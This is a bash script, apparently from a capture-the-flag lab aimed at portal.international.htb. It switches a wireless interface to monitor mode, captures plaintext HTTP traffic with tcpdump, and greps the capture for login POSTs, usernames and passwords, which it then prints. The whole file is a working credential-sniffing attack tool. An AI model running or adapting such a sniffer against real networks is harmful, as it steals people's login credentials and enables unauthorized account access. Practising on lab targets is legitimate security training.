#!/bin/bash

# this is a script that will help you to capture credentials that you will then be able to use to gain access to portal.international.htb an>

echo -e "\x1B[93m[*] Setting wlan3 to monitor mode...\x1B[0m"

ip link set wlan3 down
iw dev wlan3 set type monitor
ip link set wlan3 up
iw dev wlan3 set channel 6

echo -e "\x1B[93m[*] Listening and capturing traffic... \x1B[0m"

if tcpdump -i wlan3 -nn -s0 -A -v > traffic.pcap 'tcp port 80'; then
        echo -e "\x1B[92m[+] Traffic captured and stored in \x1B[97m'traffic.pcap'\x1B[0m\x1B[0m"
        echo -e "\x1B[93m[*] Extracting credentials and URL... \x1B[0m"
        if grep -E -i "POST /|password=|password:|username=|username:|Host:" traffic.pcap > target.txt; then
                echo -e "\x1B[92m[+] Credentials and target url extracted and stored in \x1B[0;97m'target.txt'\x1B[0m\x1B[0m"
        	url=`grep -E -i "^Host:" traffic.pcap | cut -d ":" -f 2 | cut -d " " -f 2 | cut -d " " -f 1`
		endpoint=`grep -E -i "	POST /miles/login.php HTTP/1.1" traffic.pcap | cut -d " " -f 2 | cut -d " " -f 1` 
		username=`grep -E -i "^username=" traffic.pcap | cut -d "=" -f 2 | cut -d "&" -f 1`
		password=`grep -E -i "^username=jenny&password=" traffic.pcap | cut -d "&" -f 2 | cut -d "=" -f 2 | cut -d " " -f 1`
		echo -e "\x1B[96mURL: \x1B[97mhttp://$url \x1B[0m"
		echo -e "\x1B[96mEndpoint: \x1B[97m$endpoint \x1B[0m"
		echo -e "\x1B[96mUsername: \x1B[97m$username \x1B[0m"
		echo -e "\x1B[96mPassword: \x1B[97m$password \x1B[0m"
	else
                echo -e "\x1B[91m[-] EXTRACTION FAILED!\x1B[0m"
	fi
else
        echo -e "\x1B[0;91m[-] TRAFFIC CAPTURE FAILED!\x1B[0m"
fi
